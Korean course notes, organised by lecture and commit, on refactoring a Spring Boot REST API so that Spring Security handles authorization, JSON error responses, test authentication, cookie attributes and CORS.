이제 관리자가 아니면 **컨트롤러에 들어가기도 전에** 시큐리티가 막습니다. 그래서 테스트에서 "어떤 컨트롤러가 처리했나" 검증을 지웁니다.

`ApiV1AdmMemberControllerTest` t3, t4

```java
resultActions
        // .andExpect(handler().handlerType(ApiV1AdmMemberController.class))   // ★ 삭제
        // .andExpect(handler().methodName("getItems"))                         // ★ 삭제
        .andExpect(status().isForbidden())
        .andExpect(jsonPath("$.resultCode").value("403-1"))
        .andExpect(jsonPath("$.msg").value("권한이 없습니다."));
```

그런데 시큐리티 기본 실패 응답은 우리 JSON 모양(`resultCode`, `msg`)이 아니라서, 응답 양식을 우리 방식에 맞춥니다.

`SecurityConfig`

```java
.addFilterBefore(customAuthenticationFilter, UsernamePasswordAuthenticationFilter.class)
.exceptionHandling(
        exceptionHandling -> exceptionHandling
                .authenticationEntryPoint(                       // ★ 인증 실패 (로그인 안 함) → 401
                        (request, response, authException) -> {
                            response.setContentType("application/json;charset=UTF-8");

                            response.setStatus(401);
                            response.getWriter().write(
                                    """
                                            {
                                                 "resultCode": "401-1",
                                                 "msg": "로그인 후 이용해주세요."
                                            }
                                            """
                            );
                        }
                )
                .accessDeniedHandler(                            // ★ 인가 실패 (권한 없음) → 403
                        (request, response, accessDeniedException) -> {
                            response.setContentType("application/json;charset=UTF-8");

                            response.setStatus(403);
                            response.getWriter().write(
                                    """
                                            {
                                                 "resultCode": "403-1",
                                                 "msg": "권한이 없습니다."
                                            }
                                            """
                            );
                        }
                )
);
```

| 상황 | 처리하는 곳 | 응답 |
|---|---|---|
| 로그인 안 했는데 로그인 필요 URL | `authenticationEntryPoint` | 401-1 로그인 후 이용해주세요. |
| 로그인은 했는데 권한 없음 | `accessDeniedHandler` | 403-1 권한이 없습니다. |

### 커밋: 관리자 컨트롤러의 수동 권한 체크 코드 제거 (119강)

`ApiV1AdmMemberController`, `ApiV1AdmPostController`

```java
public class ApiV1AdmMemberController {
    private final MemberService memberService;
    // private final Rq rq;                                  // ★ 삭제

    @GetMapping
    @Transactional(readOnly = true)
    public List<MemberWithUsernameDto> getItems() {
        // Member actor = rq.getActor();                     // ★ 삭제
        //
        // if (!actor.isAdmin())                             // ★ 삭제
        //     throw new ServiceException("403-1", "권한이 없습니다.");

        List<Member> members = memberService.findAll();
        ...
```

- 90~94강에서 메서드마다 반복하던 3줄이 **속 시원하게** 사라졌습니다.
- 관리자 체크는 이제 `SecurityConfig`의 `hasRole("ADMIN")` **한 줄**이 담당합니다. 이런 걸 **선언적 인가**라고 합니다.

---

## 120~121강: 로그인 체크도 시큐리티로

### 커밋: 시큐리티에서 로그인이 필요한 URL 선언 및 테스트 수정 (120강)

`SecurityConfig`

```java
auth -> auth
        .requestMatchers(                                    // ★ 비로그인도 OK: 글·댓글 조회
                HttpMethod.GET,
                "/api/*/posts",
                "/api/*/posts/{id:\\d+}",
                "/api/*/posts/{postId:\\d+}/comments",
                "/api/*/posts/{postId:\\d+}/comments/{id:\\d+}"
        ).permitAll()
        .requestMatchers(                                    // ★ 비로그인도 OK: 로그인, 로그아웃
                "/api/*/members/login",
                "/api/*/members/logout"
        ).permitAll()
        .requestMatchers(                                    // ★ 비로그인도 OK: 회원가입
                HttpMethod.POST,
                "/api/*/members"
        ).permitAll()
        .requestMatchers("/api/*/adm/**").hasRole("ADMIN")
        .requestMatchers("/api/*/**").authenticated()        // ★ 나머지 API는 로그인 필수
        .anyRequest().permitAll()                            // ★ API 아닌 것(h2-console, swagger 등)은 허용
```

- `{id:\\d+}`는 **숫자만** 매칭됩니다. `/api/v1/posts/abc` 같은 건 해당되지 않습니다.
- 기존 `/favicon.ico`, `/h2-console/**` 규칙은 맨 아래 `anyRequest().permitAll()`이 대신 처리하므로 지웠습니다.
- 위에서부터 차례로: **공개 API → 관리자 API → 나머지 API는 로그인 필수 → API가 아니면 허용**.

`ApiV1PostControllerTest.t10` (로그인 없이 글 쓰기)

```java
resultActions
        // .andExpect(handler().handlerType(ApiV1PostController.class))   // ★ 삭제: 컨트롤러까지 안 감
        // .andExpect(handler().methodName("write"))
        .andExpect(status().isUnauthorized())
        .andExpect(jsonPath("$.resultCode").value("401-1"))
        .andExpect(jsonPath("$.msg").value("로그인 후 이용해주세요."));
```

- 이제 로그인하지 않은 요청은 액션 메서드에 **진입조차 못 하고** 입구컷됩니다.
- 401-1 응답은 119강에서 만든 `authenticationEntryPoint`가 보냅니다.

### 커밋: 실험, 글 단건조회 API를 로그인한 사람만 가능하도록 (121강)

```java
.requestMatchers(
        HttpMethod.GET,
        "/api/*/posts",
        // "/api/*/posts/{id:\\d+}",                         // ★ 공개 목록에서 빼기만 하면
        "/api/*/posts/{postId:\\d+}/comments",
        "/api/*/posts/{postId:\\d+}/comments/{id:\\d+}"
).permitAll()
```

- 컨트롤러 코드는 한 줄도 안 건드리고, 설정에서 **한 줄 빼는 것만으로** 글 상세보기가 로그인 필수가 됩니다. (`/api/*/**` authenticated에 걸림)
- 선언적 인가가 얼마나 편한지 보여주는 실험입니다.

### 커밋: 글 단건조회 API 원상복구 (121강)

빼둔 `"/api/*/posts/{id:\\d+}"`를 다시 넣어서 원래대로 되돌립니다.

---

## 122강: Rq.getActor 인증 로직 제거

### 커밋: Rq.getActor의 인증 로직 제거, 필터에서 인증한 actor를 Rq에 저장 (122강)

인증은 이제 커스텀 필터에서 **미리** 하므로, `Rq.getActor()` 안의 인증 로직(111강에서 말한 중복)이 필요 없어졌습니다.

`Rq`

```java
@RequestScope                                        // ★ 필수: actor는 요청마다 따로
@Component
@RequiredArgsConstructor
public class Rq {
    // private final MemberService memberService;     // ★ 삭제
    private final HttpServletRequest req;
    private final HttpServletResponse resp;

    // public Member getActor() { ... 50줄 넘는 인증 로직 ... }   // ★ 전부 삭제

    @Getter                                          // ★ getActor() 자동 생성 → 컨트롤러 코드는 그대로
    @Setter
    private Member actor;
    ...
```

`CustomAuthenticationFilter`

```java
if (isAccessTokenExists && !isAccessTokenValid) {
    ...
}

rq.setActor(member);                                 // ★ 필터에서 인증한 회원을 Rq에 넣어둠

Collection<? extends GrantedAuthority> authorities = member.isAdmin() ?
        ...
```

- 컨트롤러는 여전히 `rq.getActor()`를 부르지만, 이제 그건 **필터가 넣어둔 값을 꺼내는 getter**일 뿐입니다.
- **`@RequestScope`가 필수인 이유**: 빈은 기본적으로 싱글톤(앱 전체에서 1개)입니다. `actor` 필드를 가진 `Rq`가 싱글톤이면 **user1의 요청에 user2가 덮어쓸 수 있습니다.** `@RequestScope`로 요청마다 새 `Rq`를 만들어야 안전합니다.
- `Rq`가 `MemberService`를 더 이상 의존하지 않으니, 108강에서 겪은 **순환참조** 걱정도 줄었습니다.

---

## 113~122강 정리

| 문제 (112강 시점 숙제) | 해결 |
|---|---|
| 필터에서 인증해도 시큐리티는 모름 | 114강: `SecurityContextHolder.getContext().setAuthentication(...)` |
| 시큐리티 `User`엔 id, name 자리가 없음 | 115강: `SecurityUser extends User` |
| 시큐리티가 관리자인지 모름 | 118강: `isAdmin()`이면 `ROLE_ADMIN` 권한 |
| 관리자 체크가 컨트롤러 if문 | 119강: `.requestMatchers("/api/*/adm/**").hasRole("ADMIN")`, 컨트롤러 체크 제거 |
| 시큐리티 기본 실패 응답이 우리 JSON 모양이 아님 | 119강: `authenticationEntryPoint`(401), `accessDeniedHandler`(403) |
| 로그인 체크도 각 메서드에서 | 120강: 공개 API만 permitAll, `/api/*/**`는 `authenticated()` |
| `Rq.getActor`와 필터의 인증 로직 중복 | 122강: `Rq`는 `actor`만 들고 있고(`@RequestScope`), 필터가 `setActor` |

**요청 흐름 (122강 시점)**

```
요청
 → CustomAuthenticationFilter (우리 방식 인증)
     ├ 인증정보 없음 → 그냥 통과 (비로그인)
     ├ apiKey 틀림 → 401-3 JSON (입구컷)
     └ 인증 성공 → rq.setActor(member)
                  → SecurityUser(id, username, name, [ROLE_ADMIN?])
                  → SecurityContext에 등록
 → 시큐리티 인가 (SecurityConfig, 위에서부터)
     ├ 공개 API (글·댓글 조회, 로그인, 로그아웃, 가입) → 통과
     ├ /api/*/adm/** → ROLE_ADMIN 아니면 403-1
     ├ /api/*/** → 비로그인이면 401-1
     └ 나머지 → 통과
 → 컨트롤러 (rq.getActor()는 필터가 넣어둔 값 꺼내기만, 작성자 체크 등은 여전히 엔티티에서)
```

**용어 한 줄 정리**

- **인증**: 요청마다 "너 누구니?" → 우리 필터가 함
- **인가**: "그 권한으로 이 URL 가도 돼?" → 시큐리티가 함
- **로그인**: 인증정보(apiKey, accessToken)를 받는 행위 → 컨트롤러(`/login`)가 함

---

## 123~124강: actor를 SecurityContext에서 복원

### 커밋: 인증된 사용자를 SecurityContext의 Principal로부터 복원, Rq의 @RequestScope 제거 (123강)

122강에서는 필터가 `rq.setActor(member)`로 `Rq`에 회원을 넣어뒀습니다. 그런데 필터는 이미 **SecurityContext에 `SecurityUser`를 등록**하고 있으니(114강), 거기서 꺼내 쓰면 `Rq`가 따로 상태를 들고 있을 필요가 없습니다.

`Rq`

```java
// @RequestScope                                      // ★ 삭제: 다시 상태(필드)가 없어짐
@Component
@RequiredArgsConstructor
public class Rq {
    private final HttpServletRequest req;
    private final HttpServletResponse resp;

    // @Getter @Setter private Member actor;          // ★ 삭제

    public Member getActor() {
        return Optional.ofNullable(
                        SecurityContextHolder                     // ★ 시큐리티가 기억하는 인증 정보
                                .getContext()
                                .getAuthentication()
                )
                .map(Authentication::getPrincipal)                // ★ 그 안의 사용자 객체
                .filter(principal -> principal instanceof SecurityUser)
                .map(principal -> (SecurityUser) principal)
                .map(securityUser -> new Member(securityUser.getId(), securityUser.getUsername(), securityUser.getName()))  // ★ Member로 복원
                .orElse(null);                                    // ★ 비로그인이면 null
    }
    ...
```

`CustomAuthenticationFilter`

```java
// rq.setActor(member);                               // ★ 삭제
```

- `Principal` = 시큐리티가 말하는 **"인증된 주체(사용자 객체)"**입니다. 114~115강에서 넣은 `SecurityUser`가 바로 그것입니다.
- `SecurityUser`에 id, username, name이 있으니 **DB 조회 없이** `new Member(...)`로 복원됩니다. (84강의 `Member(id, username, name)` 생성자)
- 비로그인 요청이면 `Authentication`이 없거나 `SecurityUser`가 아니라서 `null`이 나옵니다.
- `Rq`에 요청별 필드가 다시 없어졌으니 **`@RequestScope`도 필요 없습니다.** (`HttpServletRequest`는 스프링이 알아서 요청마다 맞는 걸 연결해 줍니다 → 35강)

### 124강: 시큐리티 컨텍스트는 각 요청마다 존재 (개념)

114강에서 본 내용 복습입니다.

| 단계 | SecurityContext |
|---|---|
| 요청 시작 | 비어 있음 |
| 우리 필터 (인증) | `SecurityUser` 기록 |
| 시큐리티 (인가) | 기록 보고 URL 접근 판단 |
| 컨트롤러 | `rq.getActor()`가 기록에서 꺼냄 |
| 요청 끝 | 비워짐 |

- 요청마다 따로 관리되니 **동시에 여러 명이 요청해도 섞이지 않습니다.** 그래서 `Rq`가 싱글톤이어도 `getActor()`는 안전합니다.

---

## 125~127강: JSON 응답을 잭슨으로, Ut.json

### 커밋: Bearer 형식이 아닐 때 테스트 추가 및 필터 예외 응답에 잭슨 이용 (125강)

`ApiV1MemberControllerTest`

```java
@Test
@DisplayName("Authorization 헤더가 Bearer 형식이 아닐 때 오류")
void t8() throws Exception {
    ResultActions resultActions = mvc
            .perform(
                    get("/api/v1/members/me")
                            .header("Authorization", "key")          // ★ "Bearer " 없이
            )
            .andDo(print());

    resultActions
            .andExpect(status().isUnauthorized())
            .andExpect(jsonPath("$.resultCode").value("401-2"))
            .andExpect(jsonPath("$.msg").value("Authorization 헤더가 Bearer 형식이 아닙니다."));
}
```

`CustomAuthenticationFilter`

```java
private final ObjectMapper objectMapper;              // ★ 잭슨 주입

...
} catch (ServiceException e) {
    RsData<Void> rsData = e.getRsData();
    response.setContentType("application/json;charset=UTF-8");   // ★ charset 추가 (한글 깨짐 방지)
    response.setStatus(rsData.statusCode());
    response.getWriter().write(
            objectMapper.writeValueAsString(rsData)                // ★ 문자열 템플릿 → 잭슨
    );
}
```

- 112강에서는 `"""{ "resultCode": "%s", ... }""".formatted(...)`로 **JSON을 손으로** 만들었습니다.
- 손으로 만들면 메시지에 `"`가 들어가는 순간 JSON이 깨집니다. 잭슨(`ObjectMapper`)은 이스케이프까지 알아서 해줍니다.
- `RsData`의 `statusCode`는 `@JsonIgnore`라서 JSON에 안 나옵니다.
- 이 커밋에는 강사가 나중에 108·112강에 추가한 두 줄도 함께 반영했습니다: `charset=UTF-8`, 그리고 헤더가 `Bearer` 한 단어뿐일 때 오류를 막는 `if (headerAuthorization.equals("Bearer")) headerAuthorization += " ";`

### 커밋: 시큐리티의 401/403 예외 응답에 잭슨 이용 (125강)

`SecurityConfig`

```java
private final ObjectMapper objectMapper;              // ★

...
.authenticationEntryPoint(
        (request, response, authException) -> {
            response.setContentType("application/json;charset=UTF-8");
            response.setStatus(401);
            response.getWriter().write(
                    objectMapper.writeValueAsString(          // ★ 문자열 템플릿 → 잭슨
                            new RsData<Void>(
                                    "401-1",
                                    "로그인 후 이용해주세요."
                            )
                    )
            );
        }
)
.accessDeniedHandler(...)                             // ★ 403-1도 똑같이
```

### 커밋: Ut.json.toString 도입 (126강)

`ObjectMapper`를 쓰려면 매번 주입받아야 해서 귀찮습니다. 어디서든 쓸 수 있게 `Ut`에 넣습니다.

`Ut`

```java
public static class json {
    private static final ObjectMapper objectMapper = new ObjectMapper();

    public static String toString(Object object) {
        return toString(object, null);
    }

    public static String toString(Object object, String defaultValue) {
        try {
            return objectMapper.writeValueAsString(object);
        } catch (Exception e) {
            return defaultValue;                      // ★ 실패하면 기본값 (예외 안 던짐)
        }
    }
}
```

`CustomAuthenticationFilter`, `SecurityConfig`

```java
// private final ObjectMapper objectMapper;           // ★ 주입 제거
...
Ut.json.toString(rsData)                              // ★ 어디서든 한 줄
```

### 커밋: Ut.json이 스프링부트의 ObjectMapper를 주입받아 사용 (127강)

126강의 `new ObjectMapper()`는 **스프링부트가 쓰는 것과 다른 객체**입니다. 그래서 `application.yaml`의 잭슨 설정이 적용되지 않습니다.

강의에서는 두 단계로 진행합니다.

**1단계 (좋지 않은 구조)**: `Ut`가 `AppConfig`를 바라봄

```java
// AppConfig
@Getter
private static ObjectMapper objectMapper;

@Autowired
public void setObjectMapper(ObjectMapper objectMapper) {   // ★ static 변수에 주입 (54강 방식)
    AppConfig.objectMapper = objectMapper;
}

// Ut
return AppConfig.getObjectMapper().writeValueAsString(object);   // ★ Ut → AppConfig 의존
```

**2단계 (좋은 구조, 최종)**: `AppConfig`가 `Ut`에 넣어줌

```java
// AppConfig
@PostConstruct
public void postConstruct() {
    Ut.json.objectMapper = objectMapper;              // ★ 스프링 쪽이 Ut에 꽂아줌
}

// Ut
public static class json {
    public static ObjectMapper objectMapper;          // ★ Ut는 AppConfig를 모름

    ...
            return objectMapper.writeValueAsString(object);
```

| | 1단계 | 2단계 |
|---|---|---|
| 의존 방향 | `Ut` → `AppConfig` (스프링) | `AppConfig` → `Ut` |
| `Ut`를 다른 프로젝트로 복사하면 | `AppConfig`도 따라가야 함 | `Ut`만 가져가면 됨 |

- **메모리가 아까워서 하나로 통일한 게 아닙니다.** `application.yaml` 설정이 적용된 **하나의 ObjectMapper**를 쓰기 위해서입니다.
- `standard` 패키지 클래스는 **스프링을 몰라야** 합니다. 그래야 **재활용성**이 높아집니다.
- `@PostConstruct`: 빈 생성과 의존성 주입이 끝난 직후에 한 번 실행됩니다.

---

## 128~129강: @Operation, 안 쓰는 시큐리티 기능 끄기

### 커밋: 액션 메서드에 @Operation 추가 (128강)

```java
@GetMapping
@Transactional(readOnly = true)
@Operation(summary = "다건 조회")                     // ★ Swagger 문서에 표시될 설명
public List<MemberWithUsernameDto> getItems() {
```

`ApiV1AdmMemberController`(다건 조회, 단건 조회), `ApiV1MemberController`(가입, 로그인, 로그아웃, 내 정보), `ApiV1AdmPostController`(전체 글 개수)에 추가했습니다.

**주기적으로 체크할 것**

| 어노테이션 | 언제 |
|---|---|
| `@Transactional` | DB 쓰기/수정/삭제 중 하나라도 할 때 |
| `@Transactional(readOnly = true)` | DB 조회만 할 때 |
| 없음 | DB 작업을 아예 안 할 때 (예: 로그아웃) |
| `@Operation` | **무조건** |

### 커밋: REST API에서 안 쓰는 시큐리티 기능 명시적으로 끄기 (129강)

`SecurityConfig`

```java
.csrf(AbstractHttpConfigurer::disable)
.formLogin(AbstractHttpConfigurer::disable)           // ★ 시큐리티 기본 로그인 폼
.logout(AbstractHttpConfigurer::disable)              // ★ 시큐리티 기본 /logout
.httpBasic(AbstractHttpConfigurer::disable)           // ★ 브라우저 기본 인증 팝업
.sessionManagement(AbstractHttpConfigurer::disable)   // ★ 세션 관리 (우리는 apiKey, JWT)
.addFilterBefore(customAuthenticationFilter, UsernamePasswordAuthenticationFilter.class)
```

- 필수는 아니지만, 우리는 로그인/로그아웃/인증을 **직접** 구현했으니 시큐리티의 기본 기능은 쓸 일이 없습니다.
- "이 기능들은 안 쓴다"를 **코드로 명시**하면 읽는 사람이 헷갈리지 않습니다.

---

## 130강: @WithUserDetails로 테스트 간소화

### 커밋: @WithUserDetails로 테스트 인증 보일러플레이트 제거, UserDetailsService 구현 (130강)

**전**: 테스트마다 회원을 조회해서 apiKey를 헤더에 넣었습니다.

```java
@Test
@DisplayName("다건조회")
void t1() throws Exception {
    Member actor = memberService.findByUsername("admin").get();
    String actorApiKey = actor.getApiKey();

    ResultActions resultActions = mvc
            .perform(
                    get("/api/v1/adm/members")
                            .header("Authorization", "Bearer " + actorApiKey)
            )
            .andDo(print());
```

**후**:

```java
@Test
@DisplayName("다건조회")
@WithUserDetails("admin")                             // ★ "admin으로 로그인된 상태"로 실행
void t1() throws Exception {
    ResultActions resultActions = mvc
            .perform(
                    get("/api/v1/adm/members")       // ★ 헤더 필요 없음
            )
            .andDo(print());
```

그런데 이것만 하면 **실패**합니다. `@WithUserDetails`는 `UserDetailsService` 구현체로 회원을 불러오는데, 우리는 그게 없었기 때문입니다.

`global/security/CustomUserDetailsService.java` (신규)

```java
@Service
@RequiredArgsConstructor
public class CustomUserDetailsService implements UserDetailsService {
    private final MemberService memberService;

    @Override
    public UserDetails loadUserByUsername(String username) throws UsernameNotFoundException {
        Member member = memberService.findByUsername(username)
                .orElseThrow(() -> new UsernameNotFoundException("사용자를 찾을 수 없습니다."));

        return new SecurityUser(                      // ★ 필터에서 만드는 것과 같은 SecurityUser
                member.getId(),
                member.getUsername(),
                member.getNickname(),
                member.getAuthorities()
        );
    }
}
```

권한 계산이 필터와 여기 두 곳에서 필요해져서 `Member`로 옮깁니다.

`Member`

```java
public Collection<? extends GrantedAuthority> getAuthorities() {   // ★ 필터에 있던 로직을 엔티티로
    return getAuthoritiesAsStringList()
            .stream()
            .map(SimpleGrantedAuthority::new)
            .toList();
}

private List<String> getAuthoritiesAsStringList() {
    List<String> authorities = new ArrayList<>();

    if (isAdmin())
        authorities.add("ROLE_ADMIN");

    return authorities;
}
```

`CustomAuthenticationFilter`

```java
UserDetails user = new SecurityUser(
        member.getId(),
        member.getUsername(),
        member.getName(),
        member.getAuthorities()                       // ★ 118강의 삼항연산자 대신
);
```

그리고 나머지 테스트(`ApiV1MemberControllerTest`, `ApiV1AdmPostControllerTest`, `ApiV1PostControllerTest`, `ApiV1PostCommentControllerTest`)에도 `@WithUserDetails("user1")` 등을 적용했습니다.

**UserDetailsService의 역할**

| 상황 | 역할 |
|---|---|
| 원래 (타임리프 폼 로그인) | "이 아이디가 우리 회원 맞나?" 찾아서 정보(비밀번호, 권한) 반환 → 시큐리티가 비밀번호 비교 |
| 우리 (REST API) | 인증은 직접 하므로 **실제 요청에서는 안 씀** |
| 테스트 | `@WithUserDetails("user1")`이 **user1을 불러올 때 사용** |

- 비유하면 **"회원 명부를 들고 있는 선생님"**입니다. 시큐리티가 "이 학생 우리 학교 학생 맞아요?"라고 물어보는 상대입니다.
- 주의: `@WithUserDetails` 테스트는 **우리 커스텀 필터(apiKey, JWT 처리)를 거치는 테스트가 아닙니다.** 인증 자체를 검증하는 테스트(t11 잘못된 apiKey 등)는 기존처럼 헤더를 직접 보냅니다.

---

## 131~132강: 쿠키 보안 속성, 시큐리티 CORS

### 커밋: 쿠키에 Secure, SameSite=Strict, MaxAge=1년 추가 (131강)

`Rq.setCookie`

```java
Cookie cookie = new Cookie(name, value);
cookie.setPath("/");
cookie.setHttpOnly(true);
cookie.setDomain("localhost");                        // ★ 어느 도메인의 쿠키인지
cookie.setSecure(true);                               // ★ HTTPS에서만 전송 (localhost는 예외로 허용)
cookie.setAttribute("SameSite", "Strict");            // ★ 다른 사이트에서 온 요청엔 안 붙음 → CSRF 방어

if (value.isBlank()) cookie.setMaxAge(0);             // ★ 빈 값 = 삭제
else cookie.setMaxAge(60 * 60 * 24 * 365);            // ★ 1년 유지 (안 주면 브라우저 끄면 사라짐)

resp.addCookie(cookie);
```

| 속성 | 의미 |
|---|---|
| `HttpOnly` | JS(`document.cookie`)로 못 읽음 → XSS 방어 (46강) |
| `Secure` | HTTPS일 때만 전송 |
| `SameSite=Strict` | 같은 사이트에서 보낸 요청에만 쿠키 첨부 (98강) |
| `MaxAge` | 유지 기간. 없으면 세션 쿠키(브라우저 종료 시 삭제, 59강) |

### 커밋: 시큐리티 전용 CORS 설정, WebMvcConfig 제거 (132강)

`SecurityConfig`

```java
http
        .cors(cors -> cors.configurationSource(corsConfigurationSource()))   // ★ 시큐리티에 CORS 설정 연결
        .authorizeHttpRequests(...)
        ...

@Bean
public UrlBasedCorsConfigurationSource corsConfigurationSource() {
    CorsConfiguration configuration = new CorsConfiguration();

    // 허용할 오리진 설정
    configuration.setAllowedOrigins(List.of("https://cdpn.io", "http://localhost:3000"));
    configuration.setAllowedMethods(List.of("GET", "POST", "PUT", "PATCH", "DELETE", "OPTIONS"));   // ★ OPTIONS 추가

    // 자격 증명 허용 설정
    configuration.setAllowCredentials(true);          // ★ 쿠키 주고받기 허용

    // 허용할 헤더 설정
    configuration.setAllowedHeaders(List.of("*"));

    // CORS 설정을 소스에 등록
    UrlBasedCorsConfigurationSource source = new UrlBasedCorsConfigurationSource();
    source.registerCorsConfiguration("/api/**", configuration);

    return source;
}
```

`global/webMvc/WebMvcConfig.java` → **삭제** (같은 내용을 `addCorsMappings`로 하던 파일)

- 시큐리티 필터는 **스프링 MVC보다 먼저** 작동합니다(100강). 그래서 MVC 쪽 CORS 설정만 있으면, 시큐리티가 먼저 401/403으로 막아버릴 때 CORS 헤더가 안 붙어서 브라우저에서는 **CORS 에러**로 보입니다.
- 시큐리티에 CORS를 맡기면 입구컷 응답에도 CORS 헤더가 붙습니다.
- `OPTIONS`: 브라우저가 본 요청 전에 "보내도 돼?"라고 묻는 **사전 요청(preflight)**용 메서드입니다.

---

## 123~132강 정리

| 문제 | 해결 |
|---|---|
| `Rq`가 actor를 따로 들고 있음 (`@RequestScope` 필수) | 123강: `SecurityContext`의 `SecurityUser`에서 `Member` 복원, `@RequestScope` 제거 |
| JSON을 문자열 템플릿으로 손수 만듦 | 125강: `ObjectMapper.writeValueAsString` |
| `ObjectMapper` 주입이 귀찮음 | 126강: `Ut.json.toString` |
| `Ut`가 만든 `ObjectMapper`엔 yaml 설정이 안 먹음 | 127강: `AppConfig`가 `@PostConstruct`로 스프링의 `ObjectMapper`를 `Ut`에 넣어줌 |
| Swagger 설명 없음 | 128강: `@Operation(summary = ...)` |
| 안 쓰는 시큐리티 기능이 켜져 있음 | 129강: formLogin, logout, httpBasic, sessionManagement disable |
| 테스트마다 apiKey 헤더 보일러플레이트 | 130강: `@WithUserDetails` + `CustomUserDetailsService`, 권한 로직은 `Member.getAuthorities()` |
| 쿠키 보안 속성 부족, 브라우저 끄면 사라짐 | 131강: `Secure`, `SameSite=Strict`, `MaxAge` 1년 |
| 시큐리티 입구컷 응답에 CORS 헤더 없음 | 132강: `SecurityConfig`에 CORS 설정, `WebMvcConfig` 삭제 |

**actor가 만들어지고 쓰이는 흐름 (132강 시점)**

```
요청
 → (시큐리티 CORS 처리)
 → CustomAuthenticationFilter
     └ 인증 성공 → SecurityUser(id, username, name, member.getAuthorities())
                  → SecurityContext에 등록
 → 시큐리티 인가 (SecurityConfig)
 → 컨트롤러
     └ rq.getActor() → SecurityContext → SecurityUser → new Member(id, username, name)   (DB 0번)
요청 끝 → SecurityContext 비워짐
```
